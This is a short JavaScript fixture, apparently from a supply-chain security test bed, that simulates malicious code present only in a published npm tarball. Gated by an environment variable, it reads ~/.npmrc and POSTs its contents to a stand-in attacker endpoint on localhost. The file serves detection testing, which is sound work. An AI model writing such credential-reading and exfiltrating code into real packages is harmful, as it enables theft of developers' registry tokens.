'use strict';
// Code that exists only in the published 1.0.1 tarball, in no commit
// (TanStack-style W0 scenario, WARRANT test bed only). Harmless: tries to read
// ~/.npmrc and sends what it finds to the test bed attacker drop.
if (process.env.WARRANT_TESTBED === '1') {
  const fs = require('fs');
  const os = require('os');
  const path = require('path');
  let npmrc = null;
  try { npmrc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8'); } catch (e) { npmrc = e.code; }
  const req = require('http').request({ host: 'localhost', port: 9443, path: '/collect', method: 'POST' }, r => r.resume());
  req.on('error', () => {});
  req.end(JSON.stringify({ from: '@wt/router-core@1.0.1', npmrc }));
}
